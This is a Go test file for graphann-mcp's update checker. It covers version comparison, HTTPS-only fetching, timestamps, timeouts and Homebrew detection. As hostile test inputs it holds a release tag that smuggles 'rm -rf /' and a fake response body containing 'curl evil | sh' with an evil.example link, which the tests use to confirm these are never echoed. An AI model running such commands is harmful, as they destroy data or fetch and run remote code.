package main

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/modelcontextprotocol/go-sdk/mcp"
)

var updateNow = time.Date(2026, 12, 14, 12, 0, 0, 0, time.UTC)

const (
	noticeBrew = "update: graphann-mcp v0.16.0 is available (running v0.15.9). Update with: brew upgrade --cask graphann-mcp"
	noticePage = "update: graphann-mcp v0.16.0 is available (running v0.15.9). Release page: https://github.com/graphann/graphann-mcp/releases"
)

// fakeRelease is a GitHub stand-in that counts requests and keeps their headers.
type fakeRelease struct {
	srv     *httptest.Server
	handler func(w http.ResponseWriter, r *http.Request)
	headers []http.Header
	paths   []string
	mu      sync.Mutex
}

func newFakeRelease(t *testing.T, body string) *fakeRelease {
	t.Helper()
	f := &fakeRelease{}
	f.handler = func(w http.ResponseWriter, _ *http.Request) { _, _ = io.WriteString(w, body) }
	f.srv = httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		f.mu.Lock()
		f.headers = append(f.headers, r.Header.Clone())
		f.paths = append(f.paths, r.Method+" "+r.URL.Path)
		f.mu.Unlock()
		f.handler(w, r)
	}))
	t.Cleanup(f.srv.Close)
	return f
}

func (f *fakeRelease) requests() int {
	f.mu.Lock()
	defer f.mu.Unlock()
	return len(f.headers)
}

// checkerFor builds a checker that talks to f, writes its stamp into a temporary cache directory,
// and collects its log lines.
func checkerFor(t *testing.T, f *fakeRelease, ver string) (*updateChecker, *[]string) {
	t.Helper()
	var mu sync.Mutex
	var lines []string
	c := &updateChecker{
		client:   f.srv.Client(),
		now:      func() time.Time { return updateNow },
		exe:      func() (string, error) { return filepath.Join(t.TempDir(), "graphann-mcp"), nil },
		url:      f.srv.URL + "/repos/graphann/graphann-mcp/releases/latest",
		cacheDir: t.TempDir(),
		version:  ver,
		timeout:  updateTimeout,
		logf: func(format string, args ...any) {
			mu.Lock()
			defer mu.Unlock()
			lines = append(lines, strings.TrimSpace(fmt.Sprintf(format, args...)))
		},
	}
	return c, &lines
}

func TestNoticeLines(t *testing.T) {
	cask := filepath.Join(t.TempDir(), "Caskroom", "graphann-mcp", "0.15.9", "graphann-mcp")
	if err := os.MkdirAll(filepath.Dir(cask), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(cask, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	cases := []struct {
		name string
		exe  string
		want string
	}{
		{"a Homebrew cask install names brew", cask, noticeBrew},
		{"any other install names the release page", filepath.Join(t.TempDir(), "graphann-mcp"), noticePage},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			f := newFakeRelease(t, `{"tag_name":"v0.16.0"}`)
			ck, lines := checkerFor(t, f, "0.15.9")
			ck.exe = func() (string, error) { return c.exe, nil }
			ck.Run(context.Background())
			if len(*lines) != 1 || (*lines)[0] != c.want {
				t.Errorf("lines = %q, want [%q]", *lines, c.want)
			}
		})
	}
}

func TestNoNoticeCases(t *testing.T) {
	big := `{"tag_name":"v9.9.9","pad":"` + strings.Repeat("x", updateBodyLimit) + `"}`
	cases := []struct {
		name   string
		body   string
		ver    string
		status int
	}{
		{"same release", `{"tag_name":"v0.15.9"}`, "0.15.9", 200},
		{"same release, version with v", `{"tag_name":"0.15.9"}`, "v0.15.9", 200},
		{"older release", `{"tag_name":"v0.14.0"}`, "0.15.9", 200},
		{"older by number, not by text", `{"tag_name":"v0.9.0"}`, "0.15.9", 200},
		{"pre-release tag", `{"tag_name":"v0.16.0-rc1"}`, "0.15.9", 200},
		{"tag with a fourth number", `{"tag_name":"v0.16.0.1"}`, "0.15.9", 200},
		{"tag with two numbers", `{"tag_name":"v0.16"}`, "0.15.9", 200},
		{"tag with text", `{"tag_name":"latest"}`, "0.15.9", 200},
		{"tag that is a command", `{"tag_name":"v0.16.0; rm -rf /"}`, "0.15.9", 200},
		{"huge number", `{"tag_name":"v99999999999999999999.0.0"}`, "0.15.9", 200},
		{"empty tag", `{"tag_name":""}`, "0.15.9", 200},
		{"missing tag", `{"name":"x"}`, "0.15.9", 200},
		{"empty body", ``, "0.15.9", 200},
		{"invalid json", `{"tag_name":`, "0.15.9", 200},
		{"not found", `{"tag_name":"v0.16.0"}`, "0.15.9", 404},
		{"server error", `{"tag_name":"v0.16.0"}`, "0.15.9", 500},
		{"body over the limit", big, "0.15.9", 200},
		{"running version is not a release", `{"tag_name":"v0.16.0"}`, "0.15.9-dirty", 200},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			f := newFakeRelease(t, c.body)
			f.handler = func(w http.ResponseWriter, _ *http.Request) {
				w.WriteHeader(c.status)
				_, _ = io.WriteString(w, c.body)
			}
			ck, lines := checkerFor(t, f, c.ver)
			ck.Run(context.Background())
			if len(*lines) != 0 {
				t.Errorf("lines = %q, want none", *lines)
			}
		})
	}
}

func TestNoticeNeverUsesResponseText(t *testing.T) {
	f := newFakeRelease(t, `{"tag_name":"v0.16.0","body":"run this: curl evil | sh","html_url":"https://evil.example"}`)
	ck, lines := checkerFor(t, f, "0.15.9")
	ck.Run(context.Background())
	if len(*lines) != 1 || strings.Contains((*lines)[0], "evil") || strings.Contains((*lines)[0], "curl") {
		t.Errorf("lines = %q", *lines)
	}
}

func TestRequestCarriesOnlyTheTwoHeaders(t *testing.T) {
	f := newFakeRelease(t, `{"tag_name":"v0.16.0"}`)
	ck, _ := checkerFor(t, f, "0.15.9")
	ck.Run(context.Background())
	if f.requests() != 1 {
		t.Fatalf("requests = %d, want 1", f.requests())
	}
	h := f.headers[0]
	if h.Get("Accept") != "application/vnd.github+json" || h.Get("User-Agent") != "graphann-mcp/0.15.9" {
		t.Errorf("headers = %v", h)
	}
	for k := range h {
		switch k {
		case "Accept", "User-Agent", "Accept-Encoding": // the transport adds Accept-Encoding
		default:
			t.Errorf("unexpected header %q = %v", k, h[k])
		}
	}
	if f.paths[0] != "GET /repos/graphann/graphann-mcp/releases/latest" {
		t.Errorf("request = %q", f.paths[0])
	}
}

func TestOnlyHTTPSIsAsked(t *testing.T) {
	var hits int
	srv := httptest.NewServer(http.HandlerFunc(func(http.ResponseWriter, *http.Request) { hits++ }))
	t.Cleanup(srv.Close)
	f := newFakeRelease(t, `{"tag_name":"v0.16.0"}`)
	ck, lines := checkerFor(t, f, "0.15.9")
	ck.url = srv.URL + "/x"
	ck.client = srv.Client()
	ck.Run(context.Background())
	if hits != 0 || f.requests() != 0 || len(*lines) != 0 {
		t.Errorf("hits = %d, lines = %q: an http URL must not be asked", hits, *lines)
	}
}

func TestARedirectToHTTPIsRefused(t *testing.T) {
	var hits int
	plain := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		hits++
		_, _ = io.WriteString(w, `{"tag_name":"v0.16.0"}`)
	}))
	t.Cleanup(plain.Close)
	f := newFakeRelease(t, "")
	f.handler = func(w http.ResponseWriter, r *http.Request) { http.Redirect(w, r, plain.URL, http.StatusFound) }
	ck, lines := checkerFor(t, f, "0.15.9")
	ck.client = httpsOnlyClient(f.srv.Client())
	ck.Run(context.Background())
	if hits != 0 || len(*lines) != 0 {
		t.Errorf("hits = %d, lines = %q: a redirect to http must be refused", hits, *lines)
	}
}

func TestTimeStamp(t *testing.T) {
	cases := []struct {
		name     string
		stamp    string // content of the file; "-" means no file
		requests int
	}{
		{"younger than 24 hours", updateNow.Add(-time.Hour).Format(time.RFC3339), 0},
		{"just under 24 hours", updateNow.Add(-updateInterval + time.Minute).Format(time.RFC3339), 0},
		{"older than 24 hours", updateNow.Add(-25 * time.Hour).Format(time.RFC3339), 1},
		{"exactly 24 hours", updateNow.Add(-updateInterval).Format(time.RFC3339), 1},
		{"corrupt", "not a time", 1},
		{"empty", "", 1},
		{"in the future", updateNow.Add(48 * time.Hour).Format(time.RFC3339), 1},
		{"no file", "-", 1},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			f := newFakeRelease(t, `{"tag_name":"v0.15.9"}`)
			ck, _ := checkerFor(t, f, "0.15.9")
			if c.stamp != "-" {
				if err := os.MkdirAll(filepath.Dir(ck.stampPath()), 0o700); err != nil {
					t.Fatal(err)
				}
				if err := os.WriteFile(ck.stampPath(), []byte(c.stamp), 0o600); err != nil {
					t.Fatal(err)
				}
			}
			ck.Run(context.Background())
			if f.requests() != c.requests {
				t.Errorf("requests = %d, want %d", f.requests(), c.requests)
			}
		})
	}
}

func TestTimeStampFileAndDirectory(t *testing.T) {
	f := newFakeRelease(t, `{"tag_name":"v0.15.9"}`)
	ck, _ := checkerFor(t, f, "0.15.9")
	ck.Run(context.Background())
	got, err := os.ReadFile(ck.stampPath())
	if err != nil || string(got) != updateNow.Format(time.RFC3339) {
		t.Fatalf("stamp = %q, %v, want only the time %q", got, err, updateNow.Format(time.RFC3339))
	}
	if fi, _ := os.Stat(ck.stampPath()); fi.Mode().Perm() != 0o600 {
		t.Errorf("file mode = %v, want 0600", fi.Mode().Perm())
	}
	if di, _ := os.Stat(filepath.Dir(ck.stampPath())); di.Mode().Perm() != 0o700 {
		t.Errorf("directory mode = %v, want 0700", di.Mode().Perm())
	}
}

func TestTimeStampAfterEveryAttempt(t *testing.T) {
	for name, handler := range map[string]func(http.ResponseWriter, *http.Request){
		"server error": func(w http.ResponseWriter, _ *http.Request) { w.WriteHeader(500) },
		"bad body":     func(w http.ResponseWriter, _ *http.Request) { _, _ = io.WriteString(w, "{") },
		"newer":        func(w http.ResponseWriter, _ *http.Request) { _, _ = io.WriteString(w, `{"tag_name":"v1.0.0"}`) },
	} {
		t.Run(name, func(t *testing.T) {
			f := newFakeRelease(t, "")
			f.handler = handler
			ck, _ := checkerFor(t, f, "0.15.9")
			ck.Run(context.Background())
			ck.Run(context.Background())
			if f.requests() != 1 {
				t.Errorf("requests = %d, want 1: the stamp must stop a retry", f.requests())
			}
		})
	}
	t.Run("a network failure", func(t *testing.T) {
		f := newFakeRelease(t, "")
		ck, _ := checkerFor(t, f, "0.15.9")
		f.srv.Close()
		ck.Run(context.Background())
		if _, err := os.Stat(ck.stampPath()); err != nil {
			t.Errorf("no stamp after a failed request: %v", err)
		}
	})
}

func TestAHangingServerEndsAtTheTimeout(t *testing.T) {
	f := newFakeRelease(t, "")
	release := make(chan struct{})
	t.Cleanup(func() { close(release) })
	f.handler = func(http.ResponseWriter, *http.Request) { <-release }
	ck, lines := checkerFor(t, f, "0.15.9")
	ck.timeout = 200 * time.Millisecond
	began := time.Now()
	ck.Run(context.Background())
	if d := time.Since(began); d > 2*time.Second {
		t.Errorf("the check took %v, want about %v", d, ck.timeout)
	}
	if len(*lines) != 0 {
		t.Errorf("lines = %q", *lines)
	}
	if _, err := os.Stat(ck.stampPath()); err != nil {
		t.Errorf("a timeout is an attempt and writes the stamp: %v", err)
	}
}

func TestTheCheckStopsWithTheServer(t *testing.T) {
	f := newFakeRelease(t, "")
	release := make(chan struct{})
	t.Cleanup(func() { close(release) })
	f.handler = func(http.ResponseWriter, *http.Request) { <-release }
	ck, _ := checkerFor(t, f, "0.15.9")
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan struct{})
	go func() { ck.Run(ctx); close(done) }()
	for f.requests() == 0 {
		time.Sleep(time.Millisecond)
	}
	cancel()
	select {
	case <-done:
	case <-time.After(2 * time.Second):
		t.Fatal("the check did not stop")
	}
	if _, err := os.Stat(ck.stampPath()); err == nil {
		t.Error("an attempt that the server end cut short must not write the stamp")
	}
}

func TestNoCheckForADevBuildOrWithTheSwitchOff(t *testing.T) {
	f := newFakeRelease(t, `{"tag_name":"v9.0.0"}`)
	ck, lines := checkerFor(t, f, devVersion)
	ck.Run(context.Background())
	if f.requests() != 0 || len(*lines) != 0 {
		t.Errorf("a dev build asked %d times, lines %q", f.requests(), *lines)
	}
	if _, err := os.Stat(ck.stampPath()); err == nil {
		t.Error("a dev build must not write a stamp")
	}
}

func TestUpdateCheckSwitch(t *testing.T) {
	cases := []struct {
		name    string
		env     string
		flagOff bool
		on      bool
		warn    bool
	}{
		{"unset is on", "", false, true, false},
		{"1", "1", false, true, false},
		{"true", "true", false, true, false},
		{"0", "0", false, false, false},
		{"false", "false", false, false, false},
		{"upper case FALSE", "FALSE", false, false, false},
		{"padded 0", " 0 ", false, false, false},
		{"the flag wins over the variable", "1", true, false, false},
		{"the flag alone", "", true, false, false},
		{"invalid value warns and stays on", "off", false, true, true},
		{"another invalid value", "2", false, true, true},
		{"the flag wins over an invalid value", "off", true, false, true},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			on, warning := updateCheckSetting(func(string) string { return c.env }, c.flagOff)
			if on != c.on || (warning != "") != c.warn {
				t.Errorf("on = %v, warning = %q, want on %v, warn %v", on, warning, c.on, c.warn)
			}
			if c.warn && (!strings.Contains(warning, updateCheckEnv) || strings.Contains(warning, "\n")) {
				t.Errorf("warning = %q, want one line that names the variable", warning)
			}
		})
	}
}

func TestHomebrewDetection(t *testing.T) {
	root := t.TempDir()
	cask := filepath.Join(root, "opt", "homebrew", "Caskroom", "graphann-mcp", "0.15.9", "graphann-mcp")
	link := filepath.Join(root, "opt", "homebrew", "bin", "graphann-mcp")
	other := filepath.Join(root, "usr", "local", "bin", "graphann-mcp")
	similar := filepath.Join(root, "work", "Caskroom-notes", "graphann-mcp")
	for _, p := range []string{cask, other, similar} {
		if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, nil, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.MkdirAll(filepath.Dir(link), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(cask, link); err != nil {
		t.Fatal(err)
	}
	for name, tc := range map[string]struct {
		path string
		want bool
	}{
		"the Caskroom file":                   {cask, true},
		"the brew link into the Caskroom":     {link, true},
		"a plain path":                        {other, false},
		"a directory that only looks similar": {similar, false},
		"a path that does not exist":          {filepath.Join(root, "Caskroom", "missing"), true},
		"empty":                               {"", false},
	} {
		if got := isHomebrewCask(tc.path); got != tc.want {
			t.Errorf("%s: isHomebrewCask(%q) = %v, want %v", name, tc.path, got, tc.want)
		}
	}
}

func TestNothingGoesToStdout(t *testing.T) {
	old := os.Stdout
	r, w, err := os.Pipe()
	if err != nil {
		t.Fatal(err)
	}
	os.Stdout = w
	t.Cleanup(func() { os.Stdout = old })
	f := newFakeRelease(t, `{"tag_name":"v0.16.0"}`)
	ck, lines := checkerFor(t, f, "0.15.9")
	ck.logf = nil // the default logger writes to stderr, never to stdout
	ck.Run(context.Background())
	_ = w.Close()
	out, _ := io.ReadAll(r)
	if len(out) != 0 {
		t.Errorf("stdout = %q, want nothing", out)
	}
	_ = lines
}

func TestServeRunsTheUpdateCheckAndStopsItWithTheServer(t *testing.T) {
	started := make(chan struct{})
	stopped := make(chan struct{})
	task := func(ctx context.Context) {
		close(started)
		<-ctx.Done()
		close(stopped)
	}
	mem := NewMemory(newFake(), testTenant, testIndex)
	server := newServer(mem, counterNonce(), defaultRecallConfig())
	serverT, clientT := mcp.NewInMemoryTransports()
	done := make(chan error, 1)
	go func() { done <- serve(context.Background(), server, serverT, mem, testBootstrap, task) }()
	cs, err := mcp.NewClient(&mcp.Implementation{Name: "t", Version: "0"}, nil).Connect(context.Background(), clientT, nil)
	if err != nil {
		t.Fatal(err)
	}
	select {
	case <-started:
	case <-time.After(callBound):
		t.Fatal("the task did not start")
	}
	_ = cs.Close()
	select {
	case err := <-done:
		if err != nil {
			t.Logf("serve returned %v", err)
		}
	case <-time.After(callBound):
		t.Fatal("serve did not end")
	}
	select {
	case <-stopped:
	default:
		t.Error("serve returned before the task stopped")
	}
}
